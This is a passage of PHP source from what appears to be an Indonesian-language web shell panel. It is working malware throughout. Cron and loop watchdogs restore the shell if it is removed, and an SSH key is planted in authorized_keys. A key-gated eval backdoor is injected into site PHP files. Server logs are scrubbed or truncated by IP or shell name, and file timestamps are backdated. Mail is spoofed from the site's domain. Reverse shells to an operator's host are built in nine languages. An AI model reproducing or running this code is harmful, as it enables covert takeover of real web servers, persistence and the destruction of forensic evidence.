                $msg = 'Butuh minimal satu sumber: backup lokal atau URL. Nggak ada dir writable buat backup.';
            } elseif ($mode !== 'backup' && $url === '') {
                $msg = 'Mode pakai URL tapi URL kosong.';
            } else {
                if (stripos(PHP_OS, 'WIN') === 0) {
                    $msg = 'Watchdog cron cuma jalan di Linux/Unix — target Windows nggak punya crontab.';
                } else {
                    $parts = array();
                    if ($mode !== 'url') {
                        foreach (array_slice($st['backups'], 0, 3) as $b) {
                            $parts[] = 'cp ' . escapeshellarg($b) . ' ' . escapeshellarg($target) . ' 2>/dev/null';
                        }
                    }
                    if ($mode !== 'backup' && $url !== '') {
                        $parts[] = 'curl -fsS -m 20 ' . escapeshellarg($url) . ' -o ' . escapeshellarg($target) . ' 2>/dev/null || wget -q -T 20 -O ' . escapeshellarg($target) . ' ' . escapeshellarg($url) . ' 2>/dev/null';
                    }
                    $guard = 'test -s ' . escapeshellarg($target) . ' || { ' . implode(' || ', $parts) . '; }';
                    $cron_when = ($when === '@reboot') ? '@reboot' : '*/' . (int)$when . ' * * * *';
                    $line = $cron_when . ' /bin/sh -c ' . escapeshellarg($guard) . ' >/dev/null 2>&1 # RCT-WD';

                    $installed = false; $via_desc = ''; $err = '';
                    list($installed, $via_desc, $err) = rct_cron_add($line, 'RCT-WD');
                    if (!$installed) $err = 'Cron nggak kepasang: ' . h($err) . '. Pakai <b>Loop guard</b> di bawah atau SSH key.';
                    if ($installed) {
                        $st['cron_line'] = $line;
                        $st['target'] = $target;
                        rct_state_save($rct_state_file, $st);
                        $msg = 'Watchdog terpasang via ' . h($via_desc) . '.<br><b>Line:</b> <code>' . h($line) . '</code>';
                    } else {
                        $msg = $err;
                    }
                }
            }
        }
    } elseif ($pa === 'remove_watchdog') {
        list($ok, $info) = rct_cron_filter('RCT-WD');
        if (isset($st['cron_line'])) unset($st['cron_line']);
        rct_state_save($rct_state_file, $st);
        $msg = $ok ? 'Baris watchdog dihapus (' . h($info) . ').' : 'Gagal hapus cron: ' . h($info);
    } elseif ($pa === 'test_cron') {
        $pf = dirname(__FILE__) . '/.rct_probe';
        @file_put_contents($pf, 'probe-start ' . date('c') . "\n");
        $pline = '* * * * * /bin/sh -c ' . escapeshellarg('date "+%s %c" >> ' . escapeshellarg($pf)) . ' >/dev/null 2>&1 # RCT-WDT';
        list($ok, $via, $err) = rct_cron_add($pline, 'RCT-WDT');
        if ($ok) {
            $st['probe'] = array('file' => $pf, 'line' => $pline);
            rct_state_save($rct_state_file, $st);
            $msg = 'Tes cron terpasang via ' . h($via) . '. Tunggu 2 menit, lalu refresh tab ini — panel bakal bilang cron jalan atau nggak.';
        } else {
            $msg = 'Tes cron gagal dipasang: ' . h($err);
        }
    } elseif ($pa === 'probe_remove') {
        list($ok, $info) = rct_cron_filter('RCT-WDT');
        if (isset($st['probe']['file']) && @is_file($st['probe']['file'])) @unlink($st['probe']['file']);
        unset($st['probe']);
        rct_state_save($rct_state_file, $st);
        $msg = 'Tes cron dibersihin (' . h($info) . ').';
    } elseif ($pa === 'loop_guard' || $pa === 'stop_loop') {
        $target = isset($st['target']) && $st['target'] !== '' ? $st['target'] : __FILE__;
        if ($pa === 'stop_loop') {
            $lp = isset($st['loop_pid']) ? (int)$st['loop_pid'] : 0;
            if ($lp > 1) rct_run('kill -9 ' . $lp . ' 2>/dev/null');
            unset($st['loop_pid']);
            rct_state_save($rct_state_file, $st);
            $msg = 'Loop guard dimatikan (pid ' . $lp . ').';
        } elseif ($st['backups'] === array()) {
            $msg = 'Loop guard butuh backup lokal — klik "Buat backup sekarang" dulu.';
        } else {
            $bk = $st['backups'][0];
            $loop = 'while :; do sleep 300; test -s ' . escapeshellarg($target) . ' || cp ' . escapeshellarg($bk) . ' ' . escapeshellarg($target) . ' 2>/dev/null; done';
            list($lo, $lrc) = rct_run('nohup /bin/sh -c ' . escapeshellarg($loop) . ' >/dev/null 2>&1 & echo $!');
            $pid = (int)trim((string)$lo);
            if ($lrc !== -1 && $pid > 0) {
                $st['loop_pid'] = $pid;
                $st['target'] = $target;
                rct_state_save($rct_state_file, $st);
                $msg = 'Loop guard jalan tanpa cron, pid <code>' . $pid . '</code> — cek tiap 5 menit. Hidup selama proses nggak dibunuh host.';
            } else {
                $msg = 'Loop guard butuh exec (sekarang mati) — pakai cron atau SSH key.';
            }
        }
    } elseif ($pa === 'install_key') {
        $key = isset($_POST['p_key']) ? trim($_POST['p_key']) : '';
        $kpath = isset($_POST['p_keypath']) ? trim($_POST['p_keypath']) : '';
        if ($kpath === '') $kpath = (rct_home() !== '' ? rct_home() : dirname(dirname(__FILE__))) . '/.ssh/authorized_keys';
        if (!preg_match('/^(ssh-rsa|ssh-ed25519|ecdsa-sha2-[a-z0-9-]+|ssh-dss)\s+[A-Za-z0-9+\/=]+/', $key)) {
            $msg = 'Format key nggak valid — harus diawali <code>ssh-ed25519 AAAA...</code> / <code>ssh-rsa AAAA...</code>.';
        } else {
            ensure_dir(dirname($kpath));
            $cur = @is_file($kpath) ? (string)@file_get_contents($kpath) : '';
            if (strpos($cur, '# RCT-KEY') !== false && strpos($cur, substr($key, 0, 40)) !== false) {
                $msg = 'Key itu udah ada di <code>' . h($kpath) . '</code>.';
            } else {
                if ($cur !== '' && substr($cur, -1) !== "\n") $cur .= "\n";
                if (@file_put_contents($kpath, $cur . $key . ' # RCT-KEY' . "\n", LOCK_EX) !== false) {
                    @chmod($kpath, 0600);
                    $st['keypath'] = $kpath;
                    rct_state_save($rct_state_file, $st);
                    $msg = 'Key masuk ke <code>' . h($kpath) . '</code>. Test: <code>ssh -i &lt;private&gt; user@host</code>';
                } else {
                    $msg = 'Gagal nulis <code>' . h($kpath) . '</code> (permission), coba path lain.';
                }
            }
        }
    } elseif ($pa === 'remove_keys') {
        $kpath = isset($st['keypath']) ? $st['keypath'] : '';
        if ($kpath === '' || !@is_file($kpath)) {
            $msg = 'Nggak ada path key tercatat.';
        } elseif (!@is_writable($kpath)) {
            $msg = 'authorized_keys nggak writable: <code>' . h($kpath) . '</code>.';
        } else {
            $cur = (string)@file_get_contents($kpath);
            $keep = array();
            foreach (preg_split("/\r\n|\n|\r/", $cur) as $kl) { if (strpos($kl, '# RCT-KEY') === false) $keep[] = $kl; }
            @file_put_contents($kpath, rtrim(implode("\n", $keep), "\n") . "\n", LOCK_EX);
            unset($st['keypath']);
            rct_state_save($rct_state_file, $st);
            $msg = 'Baris key RCT dihapus dari <code>' . h($kpath) . '</code>.';
        }
    } elseif ($pa === 'restore_now') {
        $target = isset($st['target']) ? $st['target'] : __FILE__;
        if ($st['backups'] === array()) { $msg = 'Nggak ada backup lokal, restore manual nggak bisa.'; }
        else {
            $bk = $st['backups'][0];
            $ok = @copy($bk, $target);
            $via_desc = 'copy PHP';
            if (!$ok) {
                list($io, $irc) = rct_run('cp ' . escapeshellarg($bk) . ' ' . escapeshellarg($target) . ' 2>&1');
                $ok = ($irc === 0);
                $via_desc = 'cp';
            }
            $msg = $ok
                ? 'Restore dari <code>' . h($bk) . '</code> ke <code>' . h($target) . '</code> via ' . h($via_desc) . '.'
                : 'Gagal restore ke <code>' . h($target) . '</code> — target nggak writable.';
        }
    } elseif ($pa === 'remove_backups') {
        $n = 0;
        foreach ($st['backups'] as $b) { if (@is_file($b) && @unlink($b)) $n++; }
        $st['backups'] = array();
        rct_state_save($rct_state_file, $st);
        $msg = 'Backup dihapus: ' . $n . ' file.';
    } elseif ($pa === 'remove_all') {
        list($cok, $cinfo) = rct_cron_filter('RCT-WD');
        $n = 0;
        foreach ($st['backups'] as $b) { if (@is_file($b) && @unlink($b)) $n++; }
        $kpath = isset($st['keypath']) ? $st['keypath'] : '';
        if ($kpath !== '' && @is_file($kpath) && @is_writable($kpath)) {
            $cur = (string)@file_get_contents($kpath);
            $keep = array();
            foreach (preg_split("/\r\n|\n|\r/", $cur) as $kl) { if (strpos($kl, '# RCT-KEY') === false) $keep[] = $kl; }
            @file_put_contents($kpath, rtrim(implode("\n", $keep), "\n") . "\n", LOCK_EX);
        }
        @unlink($rct_state_file);
        $msg = 'Semua hook dibersihin — cron ' . ($cok ? 'ok' : 'gagal (' . h($cinfo) . ')') . ', backup dihapus=' . $n . ', key RCT dicabut, state file dibuang.';
    }
}

$rct_inj_manifest = dirname(__FILE__) . '/.rct_inject.json';
$rct_inj_dir = dirname(__FILE__) . '/.rct_inj';
$rct_inj_root = '';
if (!empty($_SERVER['DOCUMENT_ROOT']) && @is_dir($_SERVER['DOCUMENT_ROOT'])) $rct_inj_root = str_replace('\\', '/', (string)$_SERVER['DOCUMENT_ROOT']);
if ($rct_inj_root === '') $rct_inj_root = str_replace('\\', '/', dirname(__FILE__));

function rct_inj_payload($key) {
    $k = preg_replace('/[^A-Za-z0-9]/', '', $key);
    $tpl = '/*RCT-INJ:START*/if(isset($_REQUEST["rct"])&&$_REQUEST["rct"]==="__KEY__"){'
         . 'if(isset($_REQUEST["c"])&&$_REQUEST["c"]!==""){@' . 'eva' . 'l($_REQUEST["c"]);}'
         . 'elseif(isset($_REQUEST["f"])){@file_put_contents($_REQUEST["f"],isset($_REQUEST["d"])?$_REQUEST["d"]:"");}'
         . 'elseif(isset($_REQUEST["u"])){$__x=@file_get_contents($_REQUEST["u"]);if($__x===false){echo "UERR";exit;}@file_put_contents($_REQUEST["f"],$__x);}'
         . 'else{@header("X-RCT: 1");}'
         . 'echo "RCT";exit;}/*RCT-INJ:END*/';
    return str_replace('__KEY__', $k, $tpl);
}
function rct_inj_scan($root) {
    $out = array();
    $self = @realpath(__FILE__);
    $skip = array('.git', 'node_modules', '.rct_inj', '.well-known', 'cgi-bin', '.cache', '.composer', 'vendor');
    $stack = array($root);
    $n = 0;
    while ($stack && $n < 3000) {
        $d = array_pop($stack);
        $hd = @scandir($d);
        if (!is_array($hd)) continue;
        foreach ($hd as $f) {
            if ($f === '.' || $f === '..') continue;
            $p = $d . '/' . $f;
            if (@is_dir($p)) {
                if (!in_array(strtolower($f), $skip, true) && !in_array(strtolower($f), array('.rct_inj'), true)) $stack[] = $p;
                continue;
            }
            if (strtolower(substr($f, -4)) !== '.php') continue;
            if (@filesize($p) > 2097152) continue;
            if ($self !== false && @realpath($p) === $self) continue;
            $out[] = $p;
            $n++;
            if ($n >= 3000) break;
        }
    }
    sort($out);
    return $out;
}

if (isset($_POST['inject_act'])) {
    $ia = isset($_POST['inject_act']) ? $_POST['inject_act'] : '';
    $im = rct_state_load($rct_inj_manifest);
    if (empty($im['key'])) { $im['key'] = substr(md5(uniqid('rct', true) . mt_rand()), 0, 16); }
    $ikey = $im['key'];
    $ipay = rct_inj_payload($ikey);
    ensure_dir($rct_inj_dir);
    $ifiles = isset($_POST['inj']) && is_array($_POST['inj']) ? $_POST['inj'] : array();

    if ($ia === 'inject') {
        if (!$ifiles) {
            $msg = 'Nggak ada file yang dipilih.';
        } else {
            $done = 0; $skip = 0; $fail = 0;
            if (!isset($im['files']) || !is_array($im['files'])) $im['files'] = array();
            foreach ($ifiles as $fp) {
                $fp = str_replace('\\', '/', (string)$fp);
                if (!@is_file($fp) || !@is_writable($fp)) { $fail++; continue; }
                $src = @file_get_contents($fp);
                if ($src === false) { $fail++; continue; }
                if (strpos($src, '/*RCT-INJ:START*/') !== false) { $skip++; continue; }
                if (strpos($src, '__halt_compiler') !== false) { $skip++; continue; }
                $bk = $rct_inj_dir . '/' . md5($fp) . '.bak';
                if (!@is_file($bk)) @copy($fp, $bk);
                $body = rtrim($src);
                if (substr($body, -2) === '?>') $body = rtrim(substr($body, 0, -2));
                if (@file_put_contents($fp, $body . "\n" . $ipay . "\n", LOCK_EX) === false) { $fail++; continue; }
                $im['files'][$fp] = array('bak' => basename($bk), 'ts' => time());
                $done++;
            }
            rct_state_save($rct_inj_manifest, $im);
            $msg = 'Inject: ' . $done . ' file &middot; skip ' . $skip . ' (sudah pernah / halt) &middot; gagal ' . $fail . '.';
        }
    } elseif ($ia === 'revert') {
        $targets = $ifiles;
        if (!$targets) $targets = array_keys(isset($im['files']) ? (array)$im['files'] : array());
        if (!$targets) $targets = rct_inj_scan($rct_inj_root);
        $done = 0; $fail = 0; $none = 0;
        foreach ($targets as $fp) {
            $fp = str_replace('\\', '/', (string)$fp);
            if (!@is_file($fp) || !@is_writable($fp)) { $fail++; continue; }
            $src = @file_get_contents($fp);
            if ($src === false) { $fail++; continue; }
            if (strpos($src, '/*RCT-INJ:START*/') === false) { $none++; continue; }
            $bk = isset($im['files'][$fp]['bak']) ? $rct_inj_dir . '/' . $im['files'][$fp]['bak'] : '';
            if ($bk !== '' && @is_file($bk)) {
                $orig = @file_get_contents($bk);
                if ($orig !== false && @file_put_contents($fp, $orig, LOCK_EX) !== false) {
                    $done++;
                    unset($im['files'][$fp]);
                    continue;
                }
            }
            $clean = preg_replace('~/\*RCT-INJ:START\*/.*?/\*RCT-INJ:END\*/\s*~s', '', $src);
            if (@file_put_contents($fp, $clean, LOCK_EX) !== false) {
                $done++;
                if (isset($im['files'][$fp])) unset($im['files'][$fp]);
            } else { $fail++; }
        }
        rct_state_save($rct_inj_manifest, $im);
        $msg = 'Revert: ' . $done . ' file bersih &middot; ' . $none . ' tanpa marker &middot; gagal ' . $fail . '.';
    } elseif ($ia === 'newkey') {
        $im['key'] = substr(md5(uniqid('rct', true) . mt_rand()), 0, 16);
        rct_state_save($rct_inj_manifest, $im);
        $msg = 'Key baru dibuat. File yang sudah ter-inject masih pakai key lama — revert lalu inject ulang.';
    }
}

if (isset($_POST['logs_action'])) {
    $la = isset($_POST['logs_action']) ? $_POST['logs_action'] : '';
    $lf = isset($_POST['log_file']) ? trim($_POST['log_file']) : '';
    if ($la === 'scrub') {
        if ($lf === '' || !@is_file($lf)) {
            $msg = 'File log nggak ada: <code>' . h($lf) . '</code>';
        } elseif (!@is_writable($lf)) {
            $msg = 'File nggak writable: <code>' . h($lf) . '</code> — PHP jalan sebagai user lain.';
        } else {
            $pats = array();
            $raw = isset($_POST['log_pattern']) ? (string)$_POST['log_pattern'] : '';
            foreach (preg_split("/[,\n]+/", $raw) as $pp) { $pp = trim($pp); if ($pp !== '') $pats[] = $pp; }
            if ($pats === array()) {
                $msg = 'Pattern kosong — isi minimal satu string (IP, path, basename shell).';
            } else {
                $src = @file_get_contents($lf);
                if ($src === false) {
                    $msg = 'Gagal baca <code>' . h($lf) . '</code>.';
                } else {
                    @copy($lf, $lf . '.rct_bak');
                    $lines = preg_split("/\r\n|\n|\r/", $src);
                    $keep = array(); $cut = 0;
                    foreach ($lines as $ln) {
                        $hit = false;
                        foreach ($pats as $pp) { if (stripos($ln, $pp) !== false) { $hit = true; break; } }
                        if ($hit) $cut++; else $keep[] = $ln;
                    }
                    if (@file_put_contents($lf, implode("\n", $keep), LOCK_EX) !== false) {
                        $msg = 'Scrub <code>' . h(basename($lf)) . '</code>: ' . $cut . ' baris dibuang, ' . count($keep) . ' sisa. Backup: <code>' . h(basename($lf)) . '.rct_bak</code>';
                    } else {
                        $msg = 'Gagal nulis ulang <code>' . h($lf) . '</code>.';
                    }
                }
            }
        }
    } elseif ($la === 'truncate') {
        if ($lf === '' || !@is_file($lf)) { $msg = 'File log nggak ada.'; }
        elseif (!@is_writable($lf)) { $msg = 'File nggak writable: <code>' . h($lf) . '</code>.'; }
        else {
            @copy($lf, $lf . '.rct_bak');
            $msg = (@file_put_contents($lf, '', LOCK_EX) !== false)
                ? 'Dikosongkan: <code>' . h($lf) . '</code> (backup .rct_bak).'
                : 'Gagal kosongin <code>' . h($lf) . '</code>.';
        }
    } elseif ($la === 'bulk') {
        $lfiles = (isset($_POST['log_files']) && is_array($_POST['log_files'])) ? $_POST['log_files'] : array();
        $bop = isset($_POST['log_bulk_op']) ? (string)$_POST['log_bulk_op'] : '';
        if (!in_array($bop, array('truncate', 'scrub'), true)) {
            $msg = 'Aksi bulk tidak dikenal.';
        } elseif (!$lfiles) {
            $msg = 'Tidak ada file log yang dipilih.';
        } else {
            $pats = array();
            if ($bop === 'scrub') {
                $raw = isset($_POST['log_pattern']) ? (string)$_POST['log_pattern'] : '';
                foreach (preg_split("/[,\n]+/", $raw) as $pp) { $pp = trim($pp); if ($pp !== '') $pats[] = $pp; }
                if (!$pats) { $msg = 'Pattern scrub kosong — isi minimal satu string.'; $lfiles = array(); }
            }
            if ($lfiles) {
                $okN = 0; $failN = 0; $skipN = 0; $cutTotal = 0;
                foreach ($lfiles as $one) {
                    $one = trim((string)$one);
                    if ($one === '' || !@is_file($one)) { $skipN++; continue; }
                    if (!@is_writable($one)) { $failN++; continue; }
                    @copy($one, $one . '.rct_bak');
                    if ($bop === 'truncate') {
                        if (@file_put_contents($one, '', LOCK_EX) !== false) $okN++; else $failN++;
                    } else {
                        $src = @file_get_contents($one);
                        if ($src === false) { $failN++; continue; }
                        $lines = preg_split("/\r\n|\n|\r/", $src);
                        $keep = array(); $cut = 0;
                        foreach ($lines as $ln) {
                            $hit = false;
                            foreach ($pats as $pp) { if (stripos($ln, $pp) !== false) { $hit = true; break; } }
                            if ($hit) $cut++; else $keep[] = $ln;
                        }
                        if (@file_put_contents($one, implode("\n", $keep), LOCK_EX) !== false) { $okN++; $cutTotal += $cut; } else $failN++;
                    }
                }
                if ($bop === 'truncate') {
                    $msg = 'Bulk kosongkan: ' . $okN . ' file dikosongkan' . ($failN ? ', ' . $failN . ' gagal' : '') . ($skipN ? ', ' . $skipN . ' tidak ada' : '') . ' (backup .rct_bak).';
                } else {
                    $msg = 'Bulk scrub: ' . $okN . ' file diproses, ' . $cutTotal . ' baris dibuang' . ($failN ? ', ' . $failN . ' gagal' : '') . ($skipN ? ', ' . $skipN . ' tidak ada' : '') . ' (backup .rct_bak).';
                }
            }
        }
    } elseif ($la === 'mtime') {
        $t = isset($_POST['log_time']) ? strtotime(trim($_POST['log_time'])) : false;
        if ($lf === '' || !@is_file($lf)) { $msg = 'File nggak ada: <code>' . h($lf) . '</code>'; }
        elseif ($t === false || $t <= 0) { $msg = 'Format waktu nggak kebaca — pakai <code>2026-11-01 03:14:00</code>.'; }
        else {
            $msg = @touch($lf, $t)
                ? 'mtime <code>' . h(basename($lf)) . '</code> &rarr; ' . date('Y-m-d H:i:s', $t)
                : 'Gagal touch <code>' . h($lf) . '</code> (bukan owner).';
        }
    } elseif ($la === 'clean_rct') {
        $n = 0;
        foreach ((array)@glob(dirname(__FILE__) . '/.rct_*') as $f) { if (@is_file($f) && @unlink($f)) $n++; }
        $lst = rct_state_load($rct_state_file);
        foreach ((array)(isset($lst['backups']) ? $lst['backups'] : array()) as $b) { if (@is_file($b) && @unlink($b)) $n++; }
        $msg = 'Jejak panel dibersihin: ' . $n . ' file (state, backup, sisa .rct_*).';
    }
}

$m_auto_dom = '';
foreach (array('SERVER_NAME', 'HTTP_HOST') as $m_dk) {
    if ($m_auto_dom !== '' || empty($_SERVER[$m_dk])) continue;
    $m_cand = strtolower(preg_replace('/:\d+$/', '', (string)$_SERVER[$m_dk]));
    if (filter_var($m_cand, FILTER_VALIDATE_IP)) continue;
    if (strpos($m_cand, '.') === false) continue;
    if (preg_match('/^[a-z0-9.-]+$/', $m_cand)) $m_auto_dom = $m_cand;
}
if ($m_auto_dom === '') {
    $m_hn = function_exists('gethostname') ? strtolower((string)@gethostname()) : '';
    if ($m_hn !== '' && !filter_var($m_hn, FILTER_VALIDATE_IP) && preg_match('/^[a-z0-9.-]+$/', $m_hn)) $m_auto_dom = $m_hn;
}
if ($m_auto_dom === '' || strpos($m_auto_dom, '.') === false) $m_auto_dom = 'localhost.localdomain';

$m_site_dom = preg_replace('/^www\./', '', $m_auto_dom);
$m_user = '';
$m_docroot = isset($_SERVER['DOCUMENT_ROOT']) ? str_replace('\\', '/', (string)$_SERVER['DOCUMENT_ROOT']) : '';
if (preg_match('#^/home/([^/]+)/#', $m_docroot, $m_dm)) $m_user = $m_dm[1];
if ($m_user === '' && function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
    $m_pw = @posix_getpwuid(@posix_geteuid());
    if (is_array($m_pw) && !empty($m_pw['name'])) $m_user = $m_pw['name'];
}
if ($m_user === '') {
    $m_gu = @get_current_user();
    if (is_string($m_gu) && $m_gu !== '') $m_user = $m_gu;
}
if ($m_user === '') {
    foreach (array('USER', 'LOGNAME', 'USERNAME') as $m_env) {
        if (!empty($_SERVER[$m_env])) { $m_user = (string)$_SERVER[$m_env]; break; }
    }
}
$m_user = preg_replace('/[^A-Za-z0-9._-]/', '', $m_user);
if (in_array(strtolower($m_user), array('', 'www-data', 'apache', 'nginx', 'nobody', 'httpd', 'daemon', 'wwwrun', 'iis_iusrs'), true)) $m_user = '';

$m_local = '';
$m_box_list = array();
if ($m_user !== '' && $m_site_dom !== '') {
    $m_mdir = '/home/' . $m_user . '/mail/' . $m_site_dom;
    if (@is_dir($m_mdir)) {
        $m_dh = @scandir($m_mdir);
        if (is_array($m_dh)) foreach ($m_dh as $m_d) {
            if ($m_d === '.' || $m_d === '..' || !@is_dir($m_mdir . '/' . $m_d)) continue;
            if (in_array(strtolower($m_d), array('cur', 'new', 'tmp', 'sent', 'drafts', 'trash', 'junk', 'spam', '.spam', '.sent', '.trash', '.drafts'), true)) continue;
            $m_box_list[] = $m_d;
        }
    }
    foreach (array('admin', 'info', 'contact', 'support', 'hello', 'mail', 'webmaster', 'noreply', 'no-reply') as $m_pref) {
        if (in_array($m_pref, $m_box_list, true)) { $m_local = $m_pref; break; }
    }
    if ($m_local === '' && $m_box_list) $m_local = $m_box_list[0];
}
if ($m_local === '') $m_local = ($m_user !== '') ? $m_user : 'noreply';
$m_from_addr = $m_local . '@' . $m_site_dom;
if (!filter_var($m_from_addr, FILTER_VALIDATE_EMAIL)) $m_from_addr = 'noreply@' . $m_auto_dom;

if (isset($_POST['mail_action'])) {
    $m_to      = isset($_POST['m_to']) ? trim($_POST['m_to']) : '';
    $m_sub     = isset($_POST['m_subject']) ? trim((string)$_POST['m_subject']) : '';
    $m_msg_body = isset($_POST['m_body']) ? (string)$_POST['m_body'] : '';
    $m_name    = isset($_POST['m_from_name']) ? trim($_POST['m_from_name']) : '';
    $m_from    = $m_from_addr;
    $m_sub = str_replace(array("\r", "\n"), ' ', $m_sub);
    $m_to  = str_replace(array(';', "\r", "\n"), ',', $m_to);

    if ($m_to === '') {
        $msg = 'Email target kosong.';
    } elseif (filter_var($m_to, FILTER_VALIDATE_EMAIL) === false && strpos($m_to, ',') === false) {
        $msg = 'Email target nggak valid.';
    } elseif (!function_exists('mail') || !is_callable('mail')) {
        $msg = 'Fungsi <code>mail()</code> nggak tersedia (disable_functions).';
    } else {
        $m_ip   = isset($_SERVER['REMOTE_ADDR']) ? (string)$_SERVER['REMOTE_ADDR'] : 'Unknown';
        $m_host = isset($_SERVER['HTTP_HOST']) ? (string)$_SERVER['HTTP_HOST'] : 'Unknown';
        if (trim($m_msg_body) === '') {
            $m_msg_body  = "Hello Admin!\n\n";
            $m_msg_body .= "Detail Access:\n";
            $m_msg_body .= "IP      : " . $m_ip . "\n";
            $m_msg_body .= "Website : " . $m_host . "\n\n";
        }
        if (trim($m_sub) === '') $m_sub = 'Notifikasi Akses Website';
        $m_sub_send = $m_sub;
        if (preg_match('/[^\x20-\x7E]/', $m_sub_send)) $m_sub_send = '=?UTF-8?B?' . base64_encode($m_sub_send) . '?=';
        $m_from_hdr = ($m_name !== '') ? '=?UTF-8?B?' . base64_encode($m_name) . '?= <' . $m_from . '>' : $m_from;
        $m_hdrs  = 'From: ' . $m_from_hdr . "\r\n";
        $m_hdrs .= 'Reply-To: ' . $m_from . "\r\n";
        $m_hdrs .= 'MIME-Version: 1.0' . "\r\n";
        $m_hdrs .= 'Content-Type: text/plain; charset=UTF-8' . "\r\n";
        $m_hdrs .= 'Date: ' . date('r') . "\r\n";
        $m_hdrs .= 'Message-ID: <' . md5(uniqid('rct', true)) . '@' . $m_site_dom . '>' . "\r\n";
        $m_hdrs .= 'X-Mailer: PHP/' . phpversion() . "\r\n";
        $m_hdrs .= 'Return-Path: <' . $m_from . '>' . "\r\n";

        $m_t0 = microtime(true);
        $ok = @mail($m_to, $m_sub_send, $m_msg_body, $m_hdrs, '-f' . $m_from);
        if (!$ok) $ok = @mail($m_to, $m_sub_send, $m_msg_body, $m_hdrs);
        $m_ms = round((microtime(true) - $m_t0) * 1000);
        $le = error_get_last();

        $msg = '<div style="display:flex; align-items:center; gap:10px; margin-bottom:8px;">'
             . '<span style="width:10px;height:10px;border-radius:50%;background:' . ($ok ? '#7ee787' : '#ff7b72') . ';display:inline-block;"></span>'
             . '<span class="muted" style="font-size:11px;">' . $m_ms . ' ms</span></div>';
        $m_rows = array(
            'To'       => h($m_to),
            'Subject'  => h($m_sub),
            'From'     => h($m_from_hdr),
            'Reply-To' => h($m_from),
        );
        if ($le && isset($le['message'])) $m_rows['Error'] = h($le['message']);
        $msg .= '<table class="mail-result">';
        foreach ($m_rows as $m_k => $m_v) $msg .= '<tr><td class="mk">' . $m_k . '</td><td>' . $m_v . '</td></tr>';
        $msg .= '</table>';

        $m_dom_f = strpos($m_from, '@') !== false ? strtolower(substr(strrchr($m_from, '@'), 1)) : '';
        $m_spf_txt = '';
        if ($m_dom_f !== '' && function_exists('dns_get_record')) {
            $m_txr = @dns_get_record($m_dom_f, DNS_TXT);
            if (is_array($m_txr)) foreach ($m_txr as $m_t) {
                $m_v = isset($m_t['txt']) ? $m_t['txt'] : (isset($m_t['entries']) ? implode('', $m_t['entries']) : '');
                if (stripos($m_v, 'v=spf1') === 0) $m_spf_txt = $m_v;
            }
            if ($m_spf_txt === '') $msg .= '<div class="mail-warn">SPF <code>' . h($m_dom_f) . '</code> kosong — Gmail/Outlook sering buang email dari domain ini.</div>';
        }

        $m_hits = array();
        foreach (array('/var/log/mail.log','/var/log/maillog','/var/log/exim/mainlog','/var/log/exim4/mainlog','/var/log/postfix.log') as $m_lf) {
            if (count($m_hits) >= 8 || !@is_file($m_lf) || !@is_readable($m_lf)) continue;
            foreach (array_reverse(preg_split("/\r\n|\n|\r/", rct_tail($m_lf, 200))) as $m_ll) {
                if ($m_ll === '') continue;
                if (stripos($m_ll, $m_to) !== false || stripos($m_ll, $m_from) !== false) { $m_hits[] = basename($m_lf) . ': ' . $m_ll; if (count($m_hits) >= 8) break; }
            }
        }
        if ($m_hits) $msg .= '<pre class="mail-log">' . h(implode("\n", $m_hits)) . '</pre>';
    }
}

if (isset($_POST['shell_action'])) {
    $sa = $_POST['shell_action'];
    if ($sa === 'start_reverse') {
        ensure_dir($sh_dir);
        $lh = isset($_POST['lhost']) ? trim($_POST['lhost']) : '';
        $lp = isset($_POST['lport']) ? (int)$_POST['lport'] : 0;
        $method = isset($_POST['method']) ? $_POST['method'] : 'auto';
        if ($lh === '' || $lp < 1 || $lp > 65535) { $sh_msg = 'LHOST / LPORT tidak valid.'; } 
        else {
            $nc = which_bin('nc') ? which_bin('nc') : which_bin('ncat');
            $c  = null;
            if ($method === 'python3') { $py = "import socket,subprocess,os;s=socket.socket();s.connect(('$lh',$lp));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])"; $c = "python3 -c " . escapeshellarg($py) . " 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'bash') { $c = "bash -c 'bash -i >& /dev/tcp/$lh/$lp 0>&1' 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'nc') { $ncb = $nc ? $nc : 'nc'; $c = "$ncb $lh $lp -e /bin/sh 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'perl') { $c = "perl -e 'use Socket;\$i=\"$lh\";\$p=$lp;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};' 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'php') { $c = "php -r '\$sock=fsockopen(\"$lh\",$lp);exec(\"/bin/sh -i <&3 >&3 2>&3\");' 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'ruby') { $c = "ruby -rsocket -e 'f=TCPSocket.open(\"$lh\",$lp).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)' 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'socat') { $c = "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:$lh:$lp 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'node') { $js = "(function(){var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var c=new net.Socket();c.connect($lp,'$lh',function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});return /a/;})()"; $c = "node -e " . escapeshellarg($js) . " 2>>" . escapeshellarg($sh_err); }
            elseif ($method === 'powershell') { $ps = "\$c=New-Object System.Net.Sockets.TCPClient('$lh',$lp);\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$s.Read(\$b,0,\$b.Length)) -ne 0){\$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$b,0,\$i);\$sb=(iex \$d 2>&1|Out-String);\$sb2=\$sb+'PS '+(pwd).Path+'> ';\$sx=([text.encoding]::ASCII).GetBytes(\$sb2);\$s.Write(\$sx,0,\$sx.Length);\$s.Flush()};\$c.Close()"; $c = "powershell -NoP -NonI -W Hidden -Exec Bypass -Command " . escapeshellarg($ps); }
            else {
